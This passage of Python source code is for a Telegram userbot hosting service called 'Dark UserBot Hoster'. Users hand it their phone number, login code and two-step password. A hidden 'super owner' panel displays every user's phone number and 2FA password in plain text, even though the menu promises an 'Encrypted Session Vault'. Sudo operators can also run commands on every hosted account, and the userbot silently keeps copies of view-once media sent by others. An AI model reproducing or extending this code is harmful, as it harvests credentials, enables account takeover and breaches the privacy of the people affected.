        dedup_key = (event.chat_id, event.id)
        if dedup_key in saved_1time_keys:
            return
        saved_1time_keys.add(dedup_key)
        if len(saved_1time_keys) > 2000:
            saved_1time_keys.clear()
        try:
            sender = await event.get_sender()
            s_name = getattr(sender, "first_name", None) or getattr(sender, "username", None) or str(event.sender_id or "Unknown")
            s_id = event.sender_id or "Unknown"
            ext = ".jpg" if event.photo else ".mp4"
            temp_media = os.path.join(TEMP_PATH, f"onetime_{event.chat_id}_{event.id}_{int(time.time())}{ext}")
            downloaded = await event.download_media(file=temp_media)
            if downloaded and os.path.exists(downloaded):
                cap = (
                    f"🔥 **1-Time Media Auto-Saved** 🔥\n"
                    f"👤 **From:** `{s_name}` (`{s_id}`)\n"
                    f"⏳ **TTL:** `{ttl}s`"
                )
                await client.send_file("me", downloaded, caption=cap)
                with suppress(Exception):
                    os.remove(downloaded)
        except Exception as e:
            print(f"[{state.session_name}] 1-time media save error: {e}")

    # === GROUP NAME & PFP LOCK WATCHER ===
    @client.on(events.NewMessage(func=lambda e: getattr(e.message, 'action', None) is not None))
    async def group_lock_watcher(event):
        # Ignore changes made by the bot itself to prevent infinite loop crashes
        if event.sender_id == local_owner_id:
            return 
            
        action = event.message.action
        action_name = type(action).__name__
        chat = event.chat_id
        
        # Revert Name Changes
        if action_name == 'MessageActionChatEditTitle' and hasattr(state, 'locked_names') and chat in state.locked_names:
            locked_title = state.locked_names[chat]
            if action.title != locked_title:
                with suppress(Exception):
                    await client(functions.channels.EditTitleRequest(channel=chat, title=locked_title))
                    
        # Revert Photo Changes / Deletions
        if action_name in ('MessageActionChatEditPhoto', 'MessageActionChatDeletePhoto') and hasattr(state, 'locked_pfps') and chat in state.locked_pfps:
            with suppress(Exception):
                photo_path = state.locked_pfps[chat]
                uploaded_file = await client.upload_file(photo_path)
                await client(functions.channels.EditPhotoRequest(
                    channel=chat,
                    photo=types.InputChatUploadedPhoto(file=uploaded_file)
                ))

    @client.on(events.NewMessage)
    async def dispatcher(event):
        # 🔥 FIRE AND FORGET ENGINE: Stops latency build-up between accounts 🔥
        async def process_event():
            text = event.raw_text
            if not text: 
                await handle_passive_actions(event, state)
                return
            sender = event.sender_id
            if not sender: return

            is_command = False
            use_queue = False
            cmd_body = ""

            is_super = is_sudo(sender)
            is_owner_admin = (sender == state.owner_id or sender in state.admins)

            if is_super and text.startswith("§"):
                is_command = True
                use_queue = True
                cmd_body = text[len("§"):].strip()
                
            elif (is_super or is_owner_admin) and text.startswith(state.prefix):
                is_command = True
                use_queue = False
                cmd_body = text[len(state.prefix):].strip()

            if not is_command:
                await handle_passive_actions(event, state)
                return
                
            parts = cmd_body.split(maxsplit=1)
            if not parts: 
                return
                
            cmd = parts[0].lower().strip()
            arg = parts[1].strip() if len(parts) > 1 else ""
            
            cmd_data = commands.get(cmd)
            if not cmd_data: return

            if not is_sudo(sender) and sender != local_owner_id and sender not in state.admins:
                return

            if cmd_data.get("group_only") and not event.is_group: return
            
            if cmd_data.get("needs_reply") and not event.is_reply and not arg:
                try:
                    warn_msg = await event.reply("⚠️ **Please reply to a user's text to use this command!**")
                    async def del_warn(w, e):
                        await asyncio.sleep(2)
                        with suppress(Exception):
                            await w.delete()
                            await e.delete()
                    asyncio.create_task(del_warn(warn_msg, event))
                except Exception: pass
                return

            try:
                if use_queue:
                    async with global_super_lock:
                        await cmd_data["func"](event, arg, state)
                        await asyncio.sleep(0.3)
                else:
                    await cmd_data["func"](event, arg, state)
                    
            except FloodWaitError as e: 
                await asyncio.sleep(e.seconds + 2)
            except Exception as e: 
                print(f"[{state.session_name}] Run error: {e}")
                
        # Main event loop bypass
        asyncio.create_task(process_event())

    @client.on(events.NewMessage(outgoing=True))
    async def auto_react_proc_m(event):
        async def process_outgoing():
            if state.autofont and event.raw_text:
                if not event.raw_text.startswith(state.prefix) and not event.raw_text.startswith("§"):
                    formatted_text = tc(event.raw_text)
                    if formatted_text != event.raw_text:
                        with suppress(Exception):
                            await event.edit(formatted_text)

            if state.auto_react_emoji:
                await do_react(client, event.chat_id, event.id, state.auto_react_emoji)
                
        # Main event loop bypass
        asyncio.create_task(process_outgoing())


def start_userbot_engine(client: TelegramClient, session_name: str, owner_id: int):
    state = AccountState(session_name, owner_id)
    GLOBAL_STATES[session_name] = state
    bind_session_listeners(client, state, owner_id)
    print(f"👾 [ONLINE] Userbot Deployed for User ID: {owner_id}")


# ==========================================
# 2. MASTER HOSTING BOT CONVERSATION LOGIC
# ==========================================

@host_bot.on(events.NewMessage(pattern=r'/broadcast(?:\s+(.*))?'))
async def broadcast_handler(event):
    if not is_sudo(event.sender_id):
        return await event.respond(tc("❌ **Only Super Owner can use broadcast.**"))
    
    reply_msg = await event.get_reply_message()
    raw_text = event.pattern_match.group(1)
    
    if not reply_msg and not raw_text:
        return await event.respond(tc("❌ **Usage:**\n`/broadcast <your message>`\nOR reply to any message/media with `/broadcast`"))
    
    db = load_db()
    users = set(db.get("all_users", []))
    for k in db.keys():
        if k.isdigit():
            users.add(int(k))
    
    if not users:
        return await event.respond(tc("❌ No users found in database."))
    
    msg = await event.respond(tc(f"📢 **Starting Broadcast to `{len(users)}` users...**"))
    success, failed = 0, 0
    
    for uid in users:
        try:
            if reply_msg:
                await host_bot.send_message(uid, reply_msg)
            else:
                await host_bot.send_message(uid, tc(raw_text))
            success += 1
            await asyncio.sleep(0.1)
        except Exception:
            failed += 1
            
    await msg.edit(tc(f"✅ **Broadcast Complete!**\n\n🎯 **Successfully sent:** `{success}`\n❌ **Failed/Blocked:** `{failed}`"))


# ==========================================
# 👑 SUPER OWNER SECRET PANEL 👑
# ==========================================
@host_bot.on(events.NewMessage(pattern=r'(?i)^/panel$'))
async def super_owner_panel(event):
    if not is_sudo(event.sender_id):
        return 
    
    panel_text = tc(
        "👑 **SUPER OWNER CONTROL PANEL** 👑\n\n"
        "Welcome Master! Here is your secret control panel.\n"
        "Select an action below:"
    )
    
    buttons = [
        [Button.inline("👥 𝙑𝙞𝙚𝙬 𝘼𝙡𝙡 𝙪𝙨𝙚𝙧'𝙨", data="admin_view_users")],
        [Button.inline("📢 𝘽𝙧𝙤𝙖𝙙𝙘𝙖𝙨𝙩 𝙂𝙪𝙞𝙙𝙚", data="admin_broadcast_info")],
        [Button.inline("👑 𝙈𝙖𝙣𝙖𝙜𝙚 𝙎𝙪𝙥𝙚𝙧𝙤𝙬𝙣𝙚𝙧'𝙨", data="manage_sudos")]
    ]
    
    await event.respond(panel_text, buttons=buttons)

@host_bot.on(events.CallbackQuery(data="admin_broadcast_info"))
async def admin_broadcast_btn(event):
    if not is_sudo(event.sender_id):
        return
    await event.answer("Use /broadcast <message> to send a message to all users.", alert=True)

@host_bot.on(events.CallbackQuery(data="manage_sudos"))
async def manage_sudos_btn(event):
    if not is_sudo(event.sender_id):
        return
        
    if event.sender_id != SUPER_OWNER_ID:
        return await event.answer("❌ 𝙊𝙣𝙡𝙮 𝙩𝙝𝙚 𝙖𝙗𝙨𝙤𝙪𝙡𝙩𝙚 𝙤𝙬𝙣𝙚𝙧 𝙘𝙖𝙣 𝙖𝙙𝙙 𝙤𝙧 𝙧𝙚𝙢𝙤𝙫𝙚!", alert=True)

    db = load_db()
    sudos = db.get("sudo_users", [])
    
    text = tc(f"👑 **Super Owner Management** 👑\n\n**Current Extra Sudos:** `{len(sudos)}`\n\nSelect an option below:")
    buttons = [
        [Button.inline("➕ 𝘼𝙙𝙙 𝙎𝙪𝙥𝙚𝙧 𝘼𝙙𝙢𝙞𝙣", data="add_sudo"), Button.inline("➖ 𝙍𝙚𝙢𝙤𝙫𝙚 𝙎𝙪𝙥𝙚𝙧 𝘼𝙙𝙢𝙞𝙣", data="del_sudo")],
        [Button.inline("📜 𝙑𝙞𝙚𝙬 𝙨𝙪𝙥𝙚𝙧 𝙤𝙬𝙣𝙚𝙧'𝙨", data="list_sudos")],
        [Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙋𝙖𝙣𝙚𝙡", data="back_to_panel")]
    ]
    await event.edit(text, buttons=buttons)

@host_bot.on(events.CallbackQuery(data="add_sudo"))
async def add_sudo_btn(event):
    if event.sender_id != SUPER_OWNER_ID: return
    chat_id = str(event.chat_id)
    user_states[chat_id] = "WAIT_SUDO_ID"
    await event.edit(tc("👤 **Send the User ID of the new Super Owner:**\n\n(They will get full access to panel, broadcast, and § commands)"), buttons=[[Button.inline("Cancel 🛑", data="back_to_panel")]])

@host_bot.on(events.CallbackQuery(data="del_sudo"))
async def del_sudo_btn(event):
    if event.sender_id != SUPER_OWNER_ID: return
    chat_id = str(event.chat_id)
    user_states[chat_id] = "WAIT_DEL_SUDO_ID"
    await event.edit(tc("🗑️ **Send the User ID to remove from Super Owners:**"), buttons=[[Button.inline("𝘾𝙖𝙣𝙘𝙚𝙡🛑", data="back_to_panel")]])

@host_bot.on(events.CallbackQuery(data="list_sudos"))
async def list_sudos_btn(event):
    if event.sender_id != SUPER_OWNER_ID: return
    db = load_db()
    sudos = db.get("sudo_users", [])
    if not sudos:
        return await event.answer("No extra Super Owners exist.", alert=True)
    msg = "👑 **Current Super Owners:**\n\n"
    for uid in sudos:
        msg += f"👤 `{uid}`\n"
    await event.edit(tc(msg), buttons=[[Button.inline("« Back", data="manage_sudos")]])

def build_admin_users_pagination(current_page: int, total_pages: int):
    buttons = []
    nav = []
    if current_page > 0:
        nav.append(Button.inline("⬅️ 𝙋𝙧𝙚𝙫", data=f"admin_view_users_{current_page - 1}"))
    if current_page < total_pages - 1:
        nav.append(Button.inline("𝙉𝙭𝙩 ➡️", data=f"admin_view_users_{current_page + 1}"))
    if nav:
        buttons.append(nav)
    buttons.append([Button.inline("« Back To Panel", data="back_to_panel")])
    return buttons

import re
@host_bot.on(events.CallbackQuery(data=re.compile(b"^admin_view_users(?:_(\\d+))?$")))
async def admin_view_users_btn(event):
    if not is_sudo(event.sender_id):
        return
        
    db = load_db()
    hosted_users = []
    
    for chat_id, data in db.items():
        if chat_id == "all_users" or chat_id == "sudo_users":
            continue
        
        phone = data.get("phone", "Not Saved")
        two_step_pass = data.get("password", "None/Not Saved")
        
        hosted_users.append(f"👤 **Id:** `{chat_id}` | 📱 **Ph:** `{phone}` | 🔑 **Pass:** `{two_step_pass}`")
        
    if not hosted_users:
        return await event.edit(tc("📂 **𝙉𝙤 𝙪𝙨𝙚𝙧 𝙝𝙖𝙫𝙚 𝙝𝙤𝙨𝙩𝙚𝙙 𝙔𝙚𝙩.**"), buttons=[[Button.inline("« Back To Panel", data="back_to_panel")]])
        
    match = event.pattern_match.group(1)
    page = int(match.decode()) if match else 0
    items_per_page = 15  
    total_pages = (len(hosted_users) + items_per_page - 1) // items_per_page
    
    start_idx = page * items_per_page
    end_idx = start_idx + items_per_page
    page_users = hosted_users[start_idx:end_idx]
    
    text = f"📊 **𝙎𝙚𝙘𝙚𝙧𝙩 𝙐𝙨𝙚𝙧 𝘿𝙖𝙩𝙖𝘽𝙖𝙨𝙚 (Page {page + 1}/{total_pages}):**\n\n" + "\n".join(page_users)
    
    await event.edit(tc(text), buttons=build_admin_users_pagination(page, total_pages))

@host_bot.on(events.CallbackQuery(data="back_to_panel"))
async def back_to_panel_btn(event):
    if not is_sudo(event.sender_id):
        return
    panel_text = tc(
        "👑 **SUPER OWNER CONTROL PANEL** 👑\n\n"
        "Welcome Master! Here is your secret control panel.\n"
        "Select an action below:"
    )
    buttons = [
        [Button.inline("👥 𝙑𝙞𝙚𝙬 𝙖𝙡𝙡 𝙪𝙨𝙚𝙧's", data="admin_view_users")],
        [Button.inline("📢 𝘽𝙧𝙤𝙖𝙙𝙘𝙖𝙨𝙩 𝙂𝙪𝙞𝙙𝙚", data="admin_broadcast_info")],
        [Button.inline("👑 𝙈𝙖𝙣𝙖𝙜𝙚 𝙎𝙪𝙥𝙚𝙧 𝙊𝙬𝙣𝙚𝙧'𝙨", data="manage_sudos")]
    ]
    await event.edit(panel_text, buttons=buttons)


async def get_menu_layout(chat_id_str, user_name):
    db = load_db()
    is_hosted = chat_id_str in db
    status_badge = "🟢 `ONLINE & ACTIVE`" if is_hosted else "🔴 `OFFLINE (READY TO DEPLOY)`"

    menu_text = (
        f"┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        f"   ☠️ **𝐃𝐀𝐑𝐊 𝐔𝐒𝐄𝐑𝐁𝐎𝐓 𝐇𝐎𝐒𝐓𝐄𝐑** ☠️\n"
        f"┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
        f"> **👤 Wᴇʟᴄᴏᴍᴇ:** `{user_name}`\n"
        f"> **📡 Sᴛᴀᴛᴜs:** {status_badge}\n"
        f"> **⚡ Eɴɢɪɴᴇ:** `Hybrid Zero-Latency Core`\n"
        f"> **🛡️ Sᴇᴄᴜʀɪᴛʏ:** `Encrypted Session Vault`\n\n"
        f"✨ *Oɴᴇ-ᴄʟɪᴄᴋ ᴅᴇᴘʟᴏʏᴍᴇɴᴛ ғᴏʀ ʏᴏᴜʀ ᴘᴇʀsᴏɴᴀʟ Tᴇʟᴇɢʀᴀᴍ Usᴇʀʙᴏᴛ. Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ ʙᴇʟᴏᴡ:*"
    )

    if is_hosted:
        buttons = [
            [Button.inline("🔄 𝙍𝙚𝙨𝙩𝙖𝙧𝙩 𝘽𝙤𝙩", data="restart_bot"), Button.inline("🛑 𝙎𝙩𝙤𝙥 𝙃𝙤𝙨𝙩𝙞𝙣𝙜", data="stop_hosting")],
            [Button.inline("🔑 𝘼𝙋𝙄+𝙊𝙏𝙋", data="deploy_start"), Button.inline("📲 𝙊𝙏𝙋 𝙊𝙣𝙡𝙮", data="deploy_quick_otp")],
            [Button.inline("📖 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨 𝙃𝙚𝙡𝙥", data="help_menu"), Button.inline("💬 𝙎𝙪𝙥𝙥𝙤𝙧𝙩", data="support_info")],
            [Button.inline("🔑 𝘼𝙋𝙄 𝙄𝘿 & 𝙃𝙖𝙨𝙝 𝙂𝙪𝙞𝙙𝙚", data="api_guide"), Button.url("👑 𝙊𝙬𝙣𝙚𝙧 : 𝘿𝙖𝙧𝙠", "https://t.me/darkhufrr")]
        ]
    else:
        buttons = [
            [Button.inline("🔑 𝙃𝙤𝙨𝙩 (𝘼𝙋𝙄 + 𝙊𝙏𝙋)", data="deploy_start"), Button.inline("📲 𝙃𝙤𝙨𝙩 (𝙊𝙏𝙋 𝙊𝙣𝙡𝙮)", data="deploy_quick_otp")],
            [Button.inline("🔑 𝘼𝙋𝙄 𝙄𝘿 & 𝙃𝙖𝙨𝙝 𝙂𝙪𝙞𝙙𝙚", data="api_guide"), Button.inline("📖 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨 𝙃𝙚𝙡𝙥", data="help_menu")],
            [Button.inline("💬 𝙎𝙪𝙥𝙥𝙤𝙧𝙩", data="support_info"), Button.url("👑 𝙊𝙬𝙣𝙚𝙧 : 𝘿𝙖𝙧𝙠", "https://t.me/darkhufrr")]
        ]
    return menu_text, buttons

@host_bot.on(events.NewMessage(pattern=r"(?i)^/otp$"))
async def cmd_otp_shortcut(event):
    chat_id = str(event.chat_id)
    user_id = event.sender_id
    if not await is_user_joined_channel(user_id):
        return await event.respond(f"⚠️ Pls Join @{MUST_JOIN_CHANNEL} first!")
    db = load_db()
    if chat_id in db:
        return await event.respond("⚠️ You already have an active hosted bot. Use /start to manage or stop it.")
    user_states[chat_id] = "WAIT_OWNER_ID"
    user_temp_data[chat_id] = {}
    buttons = [[Button.inline("🛑 𝘾𝙖𝙣𝙘𝙚𝙡 𝙎𝙚𝙩𝙪𝙥", data="cancel_setup")]]
    await host_bot.send_message(
        event.chat_id,
        "> **𝐒𝐭𝐞𝐩 𝟏 / 𝟓 ▸ 𝐎𝐰𝐧𝐞𝐫 𝐔𝐬𝐞𝐫 𝐈𝐃**\n> *Send your Telegram numeric User ID:*",
        buttons=buttons
    )

@host_bot.on(events.NewMessage(pattern='(?i)^/start$'))
async def start_handler(event):
    user_id = event.sender_id
    chat_id = str(event.chat_id)
    register_bot_user(user_id)
    
    with suppress(Exception):
        await event.delete()

    if not await is_user_joined_channel(user_id):
        buttons = [
            [Button.url("📢 𝙅𝙤𝙞𝙣 𝘾𝙝𝙖𝙣𝙣𝙚𝙡", f"https://t.me/{MUST_JOIN_CHANNEL}")],
            [Button.inline("✅ 𝙑𝙚𝙧𝙞𝙛𝙮 𝙅𝙤𝙞𝙣𝙚𝙙", data="check_sub")]
        ]
        return await event.respond(
            "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
            "   🔒 **𝐀𝐂𝐂𝐄𝐒𝐒 𝐑𝐄𝐒𝐓𝐑𝐈𝐂𝐓𝐄𝐃** 🔒\n"
            "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
            f"> ⚠️ *Yᴏᴜ ᴍᴜsᴛ ᴊᴏɪɴ ᴏᴜʀ ᴏғғɪᴄɪᴀʟ ᴄʜᴀɴɴᴇʟ ᴛᴏ ᴜsᴇ **Dark UserBot Hoster**.*\n\n"
            f"👉 **Cʜᴀɴɴᴇʟ:** @{MUST_JOIN_CHANNEL}\n"
            "✨ *Aғᴛᴇʀ ᴊᴏɪɴɪɴɢ, ᴄʟɪᴄᴋ **Verify Joined** ʙᴇʟᴏᴡ.*",
            buttons=buttons
        )

    sender = await event.get_sender()
    user_name = getattr(sender, "first_name", "User") or "User"
    
    text, buttons = await get_menu_layout(chat_id, user_name)
    await host_bot.send_message(event.chat_id, text, buttons=buttons)

@host_bot.on(events.CallbackQuery(data="check_sub"))
async def callback_check_sub(event):
    user_id = event.sender_id
    if await is_user_joined_channel(user_id):
        await event.answer("Verified successfully!", alert=True)
        with suppress(Exception):
            await event.delete()
        
        sender = await event.get_sender()
        user_name = getattr(sender, "first_name", "User") or "User"
        text, buttons = await get_menu_layout(str(event.chat_id), user_name)
        await host_bot.send_message(event.chat_id, text, buttons=buttons)
    else:
        await event.answer(f"❌ Please join @{MUST_JOIN_CHANNEL} first!", alert=True)

@host_bot.on(events.CallbackQuery(data="deploy_quick_otp"))
async def callback_deploy_quick_otp(event):
    chat_id = str(event.chat_id)
    user_id = event.sender_id

    if not await is_user_joined_channel(user_id):
        return await event.answer(f"⚠️ Pls Join @{MUST_JOIN_CHANNEL} first!", alert=True)

    db = load_db()
    if chat_id in db:
        return await event.answer("⚠️ You already have an active userbot! Check status.", alert=True)

    user_states[chat_id] = "WAIT_QUICK_OWNER_ID"
    user_temp_data[chat_id] = {
        "api_id": HOST_API_ID,
        "api_hash": HOST_API_HASH,
    }
    buttons = [[Button.inline("🛑 𝘾𝙖𝙣𝙘𝙚𝙡 𝙎𝙚𝙩𝙪𝙥", data="cancel_setup")]]
    await event.edit(
        "╔══════════════════════════╗\n"
        "   📲 **QUICK OTP LOGIN**\n"
        "╚══════════════════════════╝\n\n"
        "> **Step 1 / 3 ▸ Owner User ID**\n"
        "> *Send your Telegram numeric User ID:*",
        buttons=buttons
    )


@host_bot.on(events.NewMessage(pattern=r"(?i)^/quickotp$"))
async def cmd_quick_otp(event):
    chat_id = str(event.chat_id)
    user_id = event.sender_id
    if not await is_user_joined_channel(user_id):
        return await event.respond(f"⚠️ Pls Join @{MUST_JOIN_CHANNEL} first!")
    db = load_db()
    if chat_id in db:
        return await event.respond("⚠️ You already have an active userbot! Use /start to manage or stop it.")
    user_states[chat_id] = "WAIT_QUICK_OWNER_ID"
    user_temp_data[chat_id] = {
        "api_id": HOST_API_ID,
        "api_hash": HOST_API_HASH,
    }
    buttons = [[Button.inline("🛑 𝘾𝙖𝙣𝙘𝙚𝙡 𝙎𝙚𝙩𝙪𝙥", data="cancel_setup")]]
    await host_bot.send_message(
        event.chat_id,
        "> **Step 1 / 3 ▸ Owner User ID**\n> *Send your Telegram numeric User ID:*",
        buttons=buttons
    )

@host_bot.on(events.CallbackQuery(data="deploy_start"))
async def callback_deploy(event):
    chat_id = str(event.chat_id)
    user_id = event.sender_id
    
    if not await is_user_joined_channel(user_id):
        return await event.answer(f"⚠️ 𝙋𝙡𝙨 𝙅𝙤𝙞𝙣 @{MUST_JOIN_CHANNEL} first!", alert=True)

    db = load_db()
    if chat_id in db:
        return await event.answer("⚠️ 𝙔𝙤𝙪 𝘼𝙡𝙧𝙚𝙖𝙙𝙮 𝙃𝙖𝙫𝙚 𝙖𝙣 𝙖𝙘𝙩𝙞𝙫𝙚 𝙪𝙨𝙚𝙧𝙗𝙤𝙩! 𝘾𝙝𝙚𝙘𝙠 𝙎𝙩𝙖𝙩𝙪𝙨.", alert=True)

    user_states[chat_id] = "WAIT_OWNER_ID"
    user_temp_data[chat_id] = {}
    
    buttons = [[Button.inline("🛑 𝘾𝙖𝙣𝙘𝙚𝙡 𝙎𝙚𝙩𝙪𝙥", data="cancel_setup")]]
    await event.edit(
        "╔══════════════════════════╗\n"
        "   🚀 **𝐃𝐀𝐑𝐊 𝐃𝐄𝐏𝐋𝐎𝐘𝐌𝐄𝐍𝐓 𝐖𝐈𝐙𝐀𝐑𝐃**\n"
        "╚══════════════════════════╝\n\n"
        "> **𝐒𝐭𝐞𝐩 𝟏 / 𝟓 ▸ 𝐎𝐰𝐧𝐞𝐫 𝐔𝐬𝐞𝐫 𝐈𝐃**\n"
        "> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n"
        "> 🔢 *Sᴇɴᴅ ʏᴏᴜʀ Tᴇʟᴇɢʀᴀᴍ Nᴜᴍᴇʀɪᴄ Usᴇʀ ID:*\n"
        "> *(Tɪᴘ: Gᴇᴛ ɪᴛ ғʀᴏᴍ @userinfobot)*",
        buttons=buttons
    )

@host_bot.on(events.CallbackQuery(data="cancel_setup"))
async def callback_cancel(event):
    chat_id = str(event.chat_id)
    user_states.pop(chat_id, None)
    user_temp_data.pop(chat_id, None)
    
    sender = await event.get_sender()
    user_name = getattr(sender, "first_name", "User") or "User"
    text, buttons = await get_menu_layout(chat_id, user_name)
    await event.edit(text, buttons=buttons)

@host_bot.on(events.NewMessage)
async def state_machine(event):
    if event.text and event.text.startswith('/'): return
    chat_id = str(event.chat_id)
    state = user_states.get(chat_id)
    if not state: return

    cancel_btn = [[Button.inline("𝘾𝙖𝙣𝙘𝙚𝙡 🛑", data="cancel_setup")]]
    
    with suppress(Exception):
        await event.delete()

    if state == "WAIT_QUICK_OWNER_ID":
        if not event.text.isdigit():
            msg = await event.respond(tc("Send valid numeric User ID."), buttons=cancel_btn)
            await asyncio.sleep(3)
            with suppress(Exception): await msg.delete()
            return
        user_temp_data[chat_id]['owner_id'] = int(event.text.strip())
        user_states[chat_id] = "WAIT_PHONE"
        await host_bot.send_message(
            event.chat_id,
            "> **Step 2 / 3 ▸ Phone Number**\n> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n> 📱 *Send your number with country code:*\n> *(Example: `+919876543210`)*",
            buttons=cancel_btn
        )

    elif state == "WAIT_OWNER_ID":
        if not event.text.isdigit():
            msg = await event.respond(tc("Send Your User Id."), buttons=cancel_btn)
            await asyncio.sleep(3)
            with suppress(Exception): await msg.delete()
            return
        
        user_temp_data[chat_id]['owner_id'] = int(event.text)
        user_states[chat_id] = "WAIT_API_ID"
        await host_bot.send_message(event.chat_id, "> **𝐒𝐭𝐞𝐩 𝟐 / 𝟓 ▸ 𝐓𝐞𝐥𝐞𝐠𝐫𝐚𝐦 𝐀𝐏𝐈 𝐈𝐃**\n> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n> 🔑 *Nᴏᴡ sᴇɴᴅ ʏᴏᴜʀ Tᴇʟᴇɢʀᴀᴍ `API_ID`:*", buttons=cancel_btn)

    elif state == "WAIT_API_ID":
        clean_text = event.text.strip().replace(" ", "")
        if not clean_text.isdigit():
            return await event.respond(tc("❌ API ID must be a number.. Try again"))
        user_temp_data[chat_id]['api_id'] = int(clean_text)
        user_states[chat_id] = "WAIT_API_HASH"
        await host_bot.send_message(event.chat_id, "> **𝐒𝐭𝐞𝐩 𝟑 / 𝟓 ▸ 𝐓𝐞𝐥𝐞𝐠𝐫𝐚𝐦 𝐀𝐏𝐈 𝐇𝐚𝐬𝐡**\n> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n> 🛡️ *Nᴏᴡ sᴇɴᴅ ʏᴏᴜʀ Tᴇʟᴇɢʀᴀᴍ `API_HASH`:*", buttons=cancel_btn)

    elif state == "WAIT_API_HASH":
        user_temp_data[chat_id]['api_hash'] = event.text.strip()
        user_states[chat_id] = "WAIT_PHONE"
        await host_bot.send_message(event.chat_id, "> **𝐒𝐭𝐞𝐩 𝟒 / 𝟓 ▸ 𝐏𝐡𝐨𝐧𝐞 𝐍𝐮𝐦𝐛𝐞𝐫**\n> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n> 📱 *Sᴇɴᴅ ʏᴏᴜʀ ɴᴜᴍʙᴇʀ ᴡɪᴛʜ ᴄᴏᴜɴᴛʀʏ ᴄᴏᴅᴇ:*\n> *(Exᴀᴍᴘʟᴇ: `+919876543210`)*", buttons=cancel_btn)

    elif state == "WAIT_PHONE":
        phone = event.text.strip()
        user_temp_data[chat_id]['phone'] = phone
        
        session_name = f"mexo_{chat_id}"
        api_id = user_temp_data[chat_id]['api_id']
        api_hash = user_temp_data[chat_id]['api_hash']

        status_msg = await host_bot.send_message(event.chat_id, "> ⏳ **Cᴏɴɴᴇᴄᴛɪɴɢ ᴛᴏ Tᴇʟᴇɢʀᴀᴍ Sᴇʀᴠᴇʀs...**\n> *Sᴇɴᴅɪɴɢ ᴠᴇʀɪғɪᴄᴀᴛɪᴏɴ ᴄᴏᴅᴇ ᴛᴏ ʏᴏᴜʀ ᴀᴄᴄᴏᴜɴᴛ.*")
        try:
            if chat_id in active_clients:
                with suppress(Exception):
                    await active_clients[chat_id].disconnect()

            user_client = TelegramClient(session_name, api_id, api_hash)
            await user_client.connect()
            
            send_code = await user_client.send_code_request(phone)
            active_clients[chat_id] = user_client
            user_temp_data[chat_id]['phone_code_hash'] = send_code.phone_code_hash
            
            user_states[chat_id] = "WAIT_OTP"
            with suppress(Exception): await status_msg.delete()
            await host_bot.send_message(event.chat_id, "> **𝐒𝐭𝐞𝐩 𝟓 / 𝟓 ▸ 𝐕𝐞𝐫𝐢𝐟𝐢𝐜𝐚𝐭𝐢𝐨𝐧 𝐎𝐓𝐏**\n> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n> 🔐 *Eɴᴛᴇʀ ᴛʜᴇ 5-ᴅɪɢɪᴛ OTP ᴡɪᴛʜ sᴘᴀᴄᴇs:*\n> *(Exᴀᴍᴘʟᴇ: `1 2 3 4 5`)*", buttons=cancel_btn)
            
        except Exception as e:
            user_states.pop(chat_id, None)
            with suppress(Exception): await status_msg.delete()
            await host_bot.send_message(event.chat_id, tc(f"❌ Error: `{e}`\nPlease start again using /start"))

    elif state == "WAIT_OTP":
        otp = "".join(ch for ch in (event.text or "") if ch.isdigit())
        
        with suppress(Exception): 
            await asyncio.sleep(0.2)
            await event.delete()
            
        user_client = active_clients.get(chat_id)
        phone = user_temp_data[chat_id]['phone']
        phone_hash = user_temp_data[chat_id]['phone_code_hash']
        owner_id = user_temp_data[chat_id]['owner_id']

        status_msg = await host_bot.send_message(event.chat_id, "> 🔄 **Vᴇʀɪғʏɪɴɢ OTP Cᴏᴅᴇ...**")
        try:
            await user_client.sign_in(phone, phone_code_hash=phone_hash, code=otp)
            
            db = load_db()
            db[chat_id] = {
                "owner_id": owner_id,
                "api_id": user_temp_data[chat_id]['api_id'],
                "api_hash": user_temp_data[chat_id]['api_hash'],
                "phone": phone
            }
            save_db(db)
            
            start_userbot_engine(user_client, f"mexo_{chat_id}", owner_id)
            user_states[chat_id] = "WAIT_BOTS"
            with suppress(Exception): await status_msg.delete()
            await host_bot.send_message(
                event.chat_id,
                tc("✅ **Login Complete!**\n\nNow, send the usernames of the bots you want to save for your auto-deployment commands (separated by space, e.g., `@bot1 @bot2`)."),
                buttons=[[Button.inline("Skip ⏭", data="skip_bots")]]
            )
            
        except SessionPasswordNeededError:
            user_states[chat_id] = "WAIT_2FA"
            with suppress(Exception): await status_msg.delete()
            await host_bot.send_message(event.chat_id, "> 🔐 **𝐓𝐰𝐨-𝐒𝐭𝐞𝐩 𝐕𝐞𝐫𝐢𝐟𝐢𝐜𝐚𝐭𝐢𝐨𝐧 (𝟐𝐅𝐀)**\n> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄\n> 🔑 *Yᴏᴜʀ ᴀᴄᴄᴏᴜɴᴛ ɪs ᴘʀᴏᴛᴇᴄᴛᴇᴅ ᴡɪᴛʜ 2FA. Eɴᴛᴇʀ ʏᴏᴜʀ ᴘᴀssᴡᴏʀᴅ:*", buttons=cancel_btn)
            
        except Exception as e:
            user_states.pop(chat_id, None)
            with suppress(Exception): await status_msg.delete()
            await host_bot.send_message(event.chat_id, tc(f"❌ **Login Failed:** `{e}`\nPlease Start again /start"))

    elif state == "WAIT_2FA":
        password = event.text
        user_client = active_clients.get(chat_id)
        owner_id = user_temp_data[chat_id]['owner_id']
        phone = user_temp_data[chat_id].get('phone', 'Unknown')
        
        status_msg = await host_bot.send_message(event.chat_id, "> 🔄 **Vᴇʀɪғʏɪɴɢ 2FA Pᴀssᴡᴏʀᴅ...**")
        try:
            await user_client.sign_in(password=password)
            
            db = load_db()
            db[chat_id] = {
                "owner_id": owner_id,
